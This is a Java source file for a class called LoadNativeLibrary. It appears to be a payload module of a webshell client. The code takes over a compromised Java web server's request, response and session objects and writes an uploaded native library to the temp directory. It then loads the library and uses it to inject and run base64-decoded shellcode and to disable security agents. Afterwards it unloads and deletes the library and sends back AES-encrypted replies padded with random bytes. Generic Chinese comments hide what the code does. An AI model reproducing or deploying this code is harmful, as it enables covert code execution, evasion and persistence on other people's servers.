package com.feishu.client.payload.java;

import com.unboundid.util.StaticUtils;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.lang.reflect.Method;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import java.util.UUID;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import com.feishu.client.core.AppConstants;

public class LoadNativeLibrary implements Runnable {
    public static String whatever;
    public static String action;
    public static String fileContent;
    public static String payload;
    public static String filePath;
    public static String uploadLibPath;
    private Object Request;
    private Object Response;
    private Object Session;
    private String nativeLibPath;

    /**
     * 处理 inject 业务逻辑。
     *
     * @param bArr bArr 参数
     */
    public native void inject(byte[] bArr);

    /**
     * 加载 load 相关数据或状态。
     *
     * @param bArr bArr 参数
     * @return 处理后的结果数据
     */
    public native int load(byte[] bArr);

    /**
     * 处理 freeFile 业务逻辑。
     *
     * @param str str 参数
     */
    public native void freeFile(String str);

    /**
     * 处理 selfUnload 业务逻辑。
     *
     * @param str str 参数
     */
    public native void selfUnload(String str);

    /**
     * 处理 antiAgent 业务逻辑。
     *
     */
    public native void antiAgent();

    /**
     * 作为入口方法接收上下文并触发结果写出。
     *
     * @param obj obj 参数
     * @return 处理后的结果数据
     */
    public boolean equals(Object obj) {
        Map<String, String> result = new HashMap<>();
        try {
            try {
                fillContext(obj);
                String libraryPath = loadLibrary(getFileData(uploadLibPath));
                new Thread(new LoadNativeLibrary(libraryPath)).start();
                result.put("status", "success");
                result.put("msg", "Payload加载成功");
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    return true;
                } catch (Exception e) {
                    return true;
                }
            } catch (Throwable th) {
                try {
                    Object so2 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write2 = so2.getClass().getMethod("write", byte[].class);
                    write2.invoke(so2, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so2.getClass().getMethod("flush", new Class[0]).invoke(so2, new Object[0]);
                    so2.getClass().getMethod("close", new Class[0]).invoke(so2, new Object[0]);
                } catch (Exception e2) {
                }
                throw th;
            }
        } catch (Exception e3) {
            result.put("status", "fail");
            result.put("msg", "Payload加载错误：" + e3.getMessage());
            try {
                Object so3 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write3 = so3.getClass().getMethod("write", byte[].class);
                write3.invoke(so3, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                so3.getClass().getMethod("flush", new Class[0]).invoke(so3, new Object[0]);
                so3.getClass().getMethod("close", new Class[0]).invoke(so3, new Object[0]);
                return true;
            } catch (Exception e4) {
                return true;
            }
        }
    }

    /**
     * 判断 isWindows 相关数据或状态。
     *
     * @return 处理后的结果数据
     */
    private boolean isWindows() {
        return System.getProperty("os.name").toLowerCase().indexOf("windows") >= 0;
    }

    /**
     * 加载 loadLibrary 相关数据或状态。
     *
     * @param fileContent2 fileContent2 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public String loadLibrary(byte[] fileContent2) throws Exception {
        String libSuffix = System.getProperty("os.name").toLowerCase().indexOf("windows") >= 0 ? ".dll" : ".so";
        String libPrefix = UUID.randomUUID().toString();
        String tempDir = System.getProperty("java.io.tmpdir");
        File library = new File(tempDir + File.separator + libPrefix + libSuffix);
        library.deleteOnExit();
        if (sessionGetAttribute(this.Session, "nativeLibs") == null) {
            List<String> libs = new ArrayList<>();
            libs.add(library.getAbsolutePath());
            sessionSetAttribute(this.Session, "nativeLibs", libs);
        } else {
            List<String> libs2 = (List) sessionGetAttribute(this.Session, "nativeLibs");
            for (String libPath : libs2) {
                new File(libPath).delete();
            }
            libs2.add(library.getAbsolutePath());
        }
        FileOutputStream output = new FileOutputStream(library, false);
        output.write(fileContent2);
        output.flush();
        output.close();
        System.load(library.getAbsolutePath());
        return library.getAbsolutePath();
    }

    /**
     * 加载 loadLibrary 相关数据或状态。
     *
     * @param libraryPath libraryPath 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public String loadLibrary(String libraryPath) throws Exception {
        File library = new File(libraryPath);
        library.deleteOnExit();
        if (sessionGetAttribute(this.Session, "nativeLibs") == null) {
            List<String> libs = new ArrayList<>();
            libs.add(library.getAbsolutePath());
            sessionSetAttribute(this.Session, "nativeLibs", libs);
        } else {
            List<String> libs2 = (List) sessionGetAttribute(this.Session, "nativeLibs");
            for (String libPath : libs2) {
                new File(libPath).delete();
            }
            libs2.add(library.getAbsolutePath());
        }
        System.load(library.getAbsolutePath());
        return library.getAbsolutePath();
    }

    /**
     * 执行 execute 相关数据或状态。
     *
     * @param payload2 payload2 参数
     */
    public void execute(byte[] payload2) {
    }

    public LoadNativeLibrary() {
    }

    public LoadNativeLibrary(String nativeLibPath) {
        this.nativeLibPath = nativeLibPath;
    }

    /**
     * 运行 run 相关数据或状态。
     *
     */
    @Override // java.lang.Runnable
    public void run() {
        try {
            try {
                if (action.equals("freeFile")) {
                    File libFile = new File(filePath);
                    String libFileName = libFile.getName();
                    freeFile(libFileName);
                    Thread.sleep(500L);
                    libFile.delete();
                } else if (action.equals("execute")) {
                    load(base64decode(payload));
                } else if (action.equals("antiAgent")) {
                    antiAgent();
                }
                if (isWindows()) {
                    selfUnload(this.nativeLibPath);
                }
                try {
                    Thread.sleep(500L);
                } catch (InterruptedException e) {
                }
                new File(this.nativeLibPath).delete();
            } catch (Exception e2) {
                e2.printStackTrace();
                if (isWindows()) {
                    selfUnload(this.nativeLibPath);
                }
                try {
                    Thread.sleep(500L);
                } catch (InterruptedException e3) {
                }
                new File(this.nativeLibPath).delete();
            }
        } catch (Throwable th) {
            if (isWindows()) {
                selfUnload(this.nativeLibPath);
            }
            try {
                Thread.sleep(500L);
            } catch (InterruptedException e4) {
            }
            new File(this.nativeLibPath).delete();
            throw th;
        }
    }

    /**
     * 加密 Encrypt 相关数据或状态。
     *
     * @param bs bs 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, AppConstants.AES_ALGORITHM);
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(getMagic());
        return bos.toByteArray();
    }

    /**
     * 构建 buildJson 相关数据或状态。
     *
     * @param entity entity 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                if (version.compareTo("1.9") >= 0) {
                    getClass();
                    Class<?> cls = Class.forName("java.util.Base64");
                    Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
                    value = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, value.getBytes("UTF-8"));
                } else {
                    getClass();
                    Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
                    value = ((String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, value.getBytes("UTF-8"))).replace(StaticUtils.EOL_LF, "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    /**
     * 处理 base64encode 业务逻辑。
     *
     * @param clearText clearText 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String base64encode(String clearText) throws Exception {
        String result;
        String version = System.getProperty("java.version");
        if (version.compareTo("1.9") >= 0) {
            getClass();
            Class<?> cls = Class.forName("java.util.Base64");
            Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
            result = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, clearText.getBytes("UTF-8"));
        } else {
            getClass();
            Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
            String result2 = (String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, clearText.getBytes("UTF-8"));
            result = result2.replace(StaticUtils.EOL_LF, "").replace("\r", "");
        }
        return result;
    }

    /**
     * 处理 base64decode 业务逻辑。
     *
     * @param base64Text base64Text 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] base64decode(String base64Text) throws Exception {
        byte[] result;
        String version = System.getProperty("java.version");
        if (version.compareTo("1.9") >= 0) {
            getClass();
            Class<?> cls = Class.forName("java.util.Base64");
            Object Decoder = cls.getMethod("getDecoder", null).invoke(cls, null);
            result = (byte[]) Decoder.getClass().getMethod("decode", String.class).invoke(Decoder, base64Text);
        } else {
            getClass();
            Object Decoder2 = Class.forName("sun.misc.BASE64Decoder").newInstance();
            result = (byte[]) Decoder2.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder2, base64Text);
        }
        return result;
    }

    /**
     * 填充 fillContext 相关数据或状态。
     *
     * @param obj obj 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map<String, Object> objMap = (Map) obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    /**
     * 处理 sessionGetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @return 处理后的结果数据
     */
    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionSetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @param value value 参数
     */
    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception e) {
        }
    }

    /**
     * 获取 getFileData 相关数据或状态。
     *
     * @param filePath2 filePath2 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getFileData(String filePath2) throws Exception {
        byte[] fileContent2 = new byte[0];
        FileInputStream fis = new FileInputStream(new File(filePath2));
        byte[] buffer = new byte[10240000];
        while (true) {
            int length = fis.read(buffer);
            if (length > 0) {
                fileContent2 = mergeBytes(fileContent2, Arrays.copyOfRange(buffer, 0, length));
            } else {
                fis.close();
                return fileContent2;
            }
        }
    }

    /**
     * 处理 mergeBytes 业务逻辑。
     *
     * @param a a 参数
     * @param b b 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] mergeBytes(byte[] a, byte[] b) throws Exception {
        ByteArrayOutputStream output = new ByteArrayOutputStream();
        output.write(a);
        output.write(b);
        return output.toByteArray();
    }

    /**
     * 获取 getMagic 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; i++) {
            buf[i] = (byte) random.nextInt(256);
        }
        return buf;
    }
}
